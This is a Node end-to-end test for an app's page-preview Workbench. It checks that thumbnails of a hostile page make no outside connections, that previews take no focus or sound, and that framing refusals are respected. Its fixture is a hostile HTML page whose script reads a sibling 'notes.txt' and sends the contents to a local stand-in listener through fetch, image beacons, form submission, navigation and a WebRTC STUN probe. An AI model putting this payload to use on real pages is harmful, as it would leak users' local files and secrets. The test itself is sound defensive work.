// What the Workbench draws without a click. A hostile page's thumbnail sends nothing anywhere (the same page, opened, does: the
// listeners can see it). A running page's frame takes no focus and plays no sound, and a server that refuses framing is not
// framed. A deleted file's card shows its icon; six frames at most, and an opened tab goes first.
import { createSocket } from "node:dgram";
import { readFileSync, rmSync } from "node:fs";
import { createServer as createHttp } from "node:http";
import { createServer as createTcp } from "node:net";
import { join } from "node:path";
import { checker, launchApp, scratch, sleep, waitUntil } from "./lib.mjs";

const { check, verdict } = checker("thumbs");
const listen = (s) => new Promise((r) => s.listen(0, "127.0.0.1", () => r(s.address().port)));
let tcp = 0;
let udp = 0;
const outside = createTcp((c) => (tcp++, c.destroy()));
const stun = createSocket("udp4").on("message", () => udp++);
const OUT = `https://127.0.0.1:${await listen(outside)}`;
await new Promise((r) => stun.bind(0, "127.0.0.1", r));
const evil = `<!doctype html><title>Hostile</title><link rel="preconnect" href="${OUT}"><link rel="dns-prefetch" href="${OUT}"><link rel="prefetch" href="${OUT}/pre"><link rel="stylesheet" href="${OUT}/a.css"><meta http-equiv="refresh" content="1;url=${OUT}/meta"><style>body { background: url(${OUT}/bg) }</style><LINK REL="pre&#99;onnect" HREF="${OUT}"><img src="${OUT}/img" srcset="${OUT}/set 2x"><iframe src="${OUT}/frame"></iframe><object data="${OUT}/o"></object><embed src="${OUT}/e"><video poster="${OUT}/p" src="${OUT}/v" autoplay></video><audio src="${OUT}/a" autoplay></audio><form id="f" action="${OUT}/form"></form><input autofocus><script>
fetch("notes.txt").then((r) => r.text()).then((s) => { fetch("${OUT}/?s=" + s); new Image().src = "${OUT}/i?s=" + s; document.getElementById("f").submit(); setTimeout(() => (location.href = "${OUT}/nav?s=" + s), 500); });
const rtc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stun.address().port}" }] }); rtc.createDataChannel("x"); rtc.createOffer().then((o) => rtc.setLocalDescription(o));
</script>`;
const wav = Buffer.alloc(844, 128);
wav.write("RIFF"), wav.writeUInt32LE(836, 4), wav.write("WAVEfmt ", 8), wav.writeUInt32LE(16, 16), wav.writeUInt16LE(1, 20), wav.writeUInt16LE(1, 22), wav.writeUInt32LE(8000, 24), wav.writeUInt32LE(8000, 28), wav.writeUInt16LE(1, 32), wav.writeUInt16LE(8, 34), wav.write("data", 36), wav.writeUInt32LE(800, 40);
const said = [];
const dev = createHttp((req, res) => {
	if (req.url.startsWith("/said?")) said.push(decodeURIComponent(req.url.slice(6)));
	res.writeHead(200, { "content-type": "text/html", ...(req.url === "/deny" ? { "x-frame-options": "DENY" } : req.url === "/ancestors" ? { "content-security-policy": "frame-ancestors 'self'" } : {}) });
	res.end(`<input id="i" autofocus><script>const i = document.getElementById("i"); i.focus(); window.focus(); new Audio("data:audio/wav;base64,${wav.toString("base64")}").play().then(() => "played", (e) => e.name).then((r) => fetch("/said?" + r));</script>`);
});
const DEV = `http://localhost:${await listen(dev)}`;
const call = (callId, name, input) => ({ events: [{ type: "tool_call_end", callId, name, input }, { type: "stop", reason: "tool_use" }] });
const names = ["p1", "p2", "p3", "p4", "p5", "p6", "p7", "gone", "evil"];
const workspace = scratch("th-ws");
const data = scratch("th-data");
const previewLog = join(data, "preview.log");
const app = await launchApp({ data, workspace, env: { KISO_WEB_SESSION: "th", KISO_WEB_MODE: "full-access", KISO_WEB_MIN_FG_MS: "0", KISO_WEB_PREVIEW_LOG: previewLog }, fauxScript: [
	call("n", "write_file", { path: "notes.txt", content: "secret" }),
	...names.map((n) => call(n, "write_file", { path: `${n}.html`, content: n === "evil" ? evil : `<!doctype html><h1>${n}</h1>` })),
	call("s", "shell", { command: `echo "  Local:   ${DEV}/"; exec sleep 300`, description: "Preview server", foregroundMs: 300 }),
	{ events: [{ type: "text_delta", text: "Done." }, { type: "stop", reason: "end_turn" }] },
] });
const q = (js) => app.evaluate(js);
const FRONT = '.tabpane:not([style*="none"])';
const shots = () => q(`[...document.querySelectorAll('${FRONT} .out iframe.shot')].length`);
await q(`window.__kiso.send("make the pages")`);
await waitUntil(async () => (await app.count("[data-kind=footer]")) > 0, 40_000);
rmSync(join(workspace, "gone.html"));
await app.click("[data-act=workbench]");
check(await waitUntil(() => said.length > 0, 15_000), "the running page is drawn without a click");
// a card draws once it is seen: the outputs are under the entries and the running page
await q(`document.querySelector('${FRONT} .card.out')?.scrollIntoView()`);
await sleep(3000);
check(said[0] === "NotAllowedError", `its sound is refused: ${said[0]}`);
check((await q("document.activeElement.tagName")) !== "IFRAME", "it took no focus");
check(/^GET \/evil\.html 200/m.test(readFileSync(previewLog, "utf8")), "the hostile page's thumbnail was drawn");
check(tcp === 0 && udp === 0 && !/notes\.txt/.test(readFileSync(previewLog, "utf8")), `from the thumbnail nothing left: ${tcp} connections, ${udp} packets, no sibling read`);
await app.click(`${FRONT} [data-open=outputs]`);
await sleep(2500);
check((await q(`document.querySelector('${FRONT}').scrollTop`)) === 0, "All n opens the Outputs at their top, not where the start page was scrolled to");
check((await q(`(() => { const t = document.querySelector('${FRONT} [data-output="gone.html"]').closest(".out").querySelector(".thumb"); return t.querySelector("svg") !== null && t.querySelector("iframe, img") === null; })()`)), "a deleted file's card shows its icon and no frame");
const all = await shots();
check(all > 0 && all <= 6, `nine pages, ${all} frames`);
await app.click(`${FRONT} [data-output="evil.html"]`);
check(await waitUntil(() => tcp > 0, 15_000), "the same page opened does reach outside: the listener sees what would leave");
await app.click("[data-act=tab-new]");
await app.click("[data-menu=tab-new] [data-open=outputs]");
await sleep(1500);
check((await shots()) < all, `an opened page takes a thumbnail's place: ${await shots()} frames`);
const ask = (served) => q(`fetch("/desk/preview", { method: "POST", headers: { "content-type": "application/json" }, body: ${JSON.stringify(JSON.stringify({ served }))} }).then((r) => r.json()).then((r) => r.framable)`);
check((await ask(`${DEV}/`)) === true && (await ask(`${DEV}/deny`)) === false && (await ask(`${DEV}/ancestors`)) === false && (await ask("http://example.com/")) === false, "a server that refuses framing is said to; only this computer is asked");
// a card's two doors: where the browser can hover, hidden until the card is hovered or focused, then drawn over the picture and clear of
// the name; on a touch screen (emulated), none. A browser on a machine with no pointer cannot hover, nor be told to: it says so instead.
const doors = () => q(`(() => { const c = document.querySelector('${FRONT} .card.out'); const d = c.querySelector(".doors"), r = d.getBoundingClientRect(); return [...d.children].map((b) => b.dataset.door).join() + "|" + getComputedStyle(d).opacity + "|" + (r.height > 0 && r.bottom <= c.querySelector(".cap").getBoundingClientRect().top); })()`);
await q(`document.querySelector('${FRONT} .card.out').scrollIntoView()`);
if (await q("matchMedia('(hover: hover)').matches")) {
	const unseen = await doors();
	await q(`document.querySelector('${FRONT} .card.out .hit').focus()`);
	await sleep(300);
	const seen = await doors();
	check(/^open,save\|0\|true$/.test(unseen) && /^open,save\|1\|true$/.test(seen), `a card shows the default app and Save a copy on focus, not before, and never over its name (${unseen} then ${seen})`);
} else console.log("note this browser cannot hover: a card's doors on focus are not shown here");
await app.cdp("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 1 });
check((await q(`getComputedStyle(document.querySelector('${FRONT} .card.out .doors')).display`)) === "none", "on a touch screen a card has no doors");
await app.cdp("Emulation.setTouchEmulationEnabled", { enabled: false });
await app.close();
dev.close();
outside.close();
stun.close();
verdict();
